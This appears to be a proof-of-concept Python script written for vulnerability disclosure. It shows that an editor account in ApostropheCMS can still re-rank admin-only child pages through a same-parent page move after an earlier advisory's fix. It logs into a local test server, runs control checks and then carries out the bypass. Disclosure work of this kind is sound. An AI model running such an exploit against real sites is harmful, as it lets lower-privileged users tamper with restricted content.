#!/usr/bin/env python3
# Proof: after the GHSA-wr5r-wqp2-x4fh fix, an editor can still re-rank
# children of an admin-only (board-page) parent via a same-parent page move.
import json, sys, time, urllib.request, urllib.error

BASE = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'http://127.0.0.1:3000'
PW = 'Local-test-only-0001!'
API = '/api/v1/@apostrophecms/page'


def req(method, path, body=None, tok=None):
    data = json.dumps(body).encode() if body is not None else None
    headers = {'Content-Type': 'application/json'}
    if tok:
        headers['Authorization'] = 'Bearer ' + tok
    r = urllib.request.Request(BASE + path, data=data, method=method, headers=headers)
    try:
        with urllib.request.urlopen(r, timeout=60) as resp:
            raw = resp.read()
            return resp.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw[:300]


def fail(msg):
    print('FAIL:', msg)
    sys.exit(1)


def login(user):
    s, j = req('POST', '/api/v1/@apostrophecms/login/login',
               {'username': user, 'password': PW, 'session': False})
    if s != 200 or not isinstance(j, dict) or 'token' not in j:
        fail('login failed for %s: %s %s' % (user, s, j))
    return j['token']


try:
    admin = login('siteadmin')
    editor = login('editor')
    tag = str(int(time.time() * 1000))

    def admin_create(title, ptype, target, position='lastChild'):
        s, p = req('POST', API + '?aposMode=draft',
                   {'title': title, 'type': ptype,
                    'slug': '/' + title.lower().replace(' ', '-'),
                    '_targetId': target, '_position': position}, tok=admin)
        if s != 200:
            fail('admin could not create %s: %s %s' % (title, s, p))
        s2, _ = req('POST', API + '/' + p['_id'] + '/publish', {}, tok=admin)
        if s2 != 200:
            fail('admin could not publish %s: %s' % (title, s2))
        return p['_id']

    # --- Setup (admin, test data only): a restricted board-page section with
    # two admin-only board-page children and one ordinary default-page child
    # that editors are allowed to edit.
    section = admin_create('Sec ' + tag, 'board-page', '_home')
    secret_a = admin_create('Sec A ' + tag, 'board-page', section)
    secret_b = admin_create('Sec B ' + tag, 'board-page', section)
    notice = admin_create('Sec notice ' + tag, 'default-page', section)

    def child_ranks(mode):
        sid = section.replace(':draft', ':' + mode)
        s, j = req('GET', API + '/' + sid + '?children=1&aposMode=' + mode, tok=admin)
        if s != 200:
            fail('could not read section as admin (%s)' % s)
        return {c['aposDocId']: c['rank'] for c in j['_children']}

    aid = secret_a.split(':')[0]
    bid = secret_b.split(':')[0]
    before_d = child_ranks('draft')
    before_p = child_ranks('published')
    print('admin-only children ranks before: draft', before_d, 'published', before_p)

    # --- Controls: the permission rules hold for the editor.
    s, _ = req('PATCH', API + '/' + secret_a, {'title': 'hacked'}, tok=editor)
    print('control 1: editor PATCH on admin-only page ->', s)
    if s not in (403, 404):
        fail('editor could edit admin-only page directly')

    s, _ = req('POST', API + '?aposMode=draft',
               {'title': 'Ed insert ' + tag, 'type': 'default-page',
                '_targetId': secret_a, '_position': 'before'}, tok=editor)
    print('control 2: editor insert into restricted section (before admin child) ->', s)
    if s == 200:
        fail('editor could insert under restricted section')

    s, own = req('POST', API + '?aposMode=draft',
                 {'title': 'Ed own ' + tag, 'type': 'default-page',
                  '_targetId': '_home', '_position': 'lastChild'}, tok=editor)
    if s != 200:
        fail('editor could not create own page: %s' % s)
    s, _ = req('PATCH', API + '/' + own['_id'],
               {'_targetId': section, '_position': 'firstChild'}, tok=editor)
    print('control 3: editor cross-parent move into restricted section (the fixed bug) ->', s)
    if s == 200:
        fail('fix not present: cross-parent move allowed')

    if child_ranks('draft') != before_d or child_ranks('published') != before_p:
        fail('ranks changed during controls')

    # --- Gap: same-parent move of the editable child to firstChild of the
    # restricted parent. move() skips the destination check when
    # oldParent._id === parent._id, and nudgeNewPeers() then runs a raw
    # updateMany over the admin-only siblings (draft and published).
    s, r = req('PATCH', API + '/' + notice,
               {'_targetId': section, '_position': 'firstChild'}, tok=editor)
    print('gap: editor same-parent move of editable child to firstChild ->', s)
    after_d = child_ranks('draft')
    after_p = child_ranks('published')
    print('admin-only children ranks after:  draft', after_d, 'published', after_p)

    if (s == 200 and
            after_d[aid] != before_d[aid] and after_d[bid] != before_d[bid] and
            after_p[aid] != before_p[aid] and after_p[bid] != before_p[bid]):
        print('editor (no edit/create rights on board-page) rewrote the rank of two admin-only pages')
        print('PROOF: OK')
        sys.exit(0)
    fail('ranks of admin-only pages were not changed')
except SystemExit:
    raise
except Exception as e:
    fail('error: %r' % (e,))
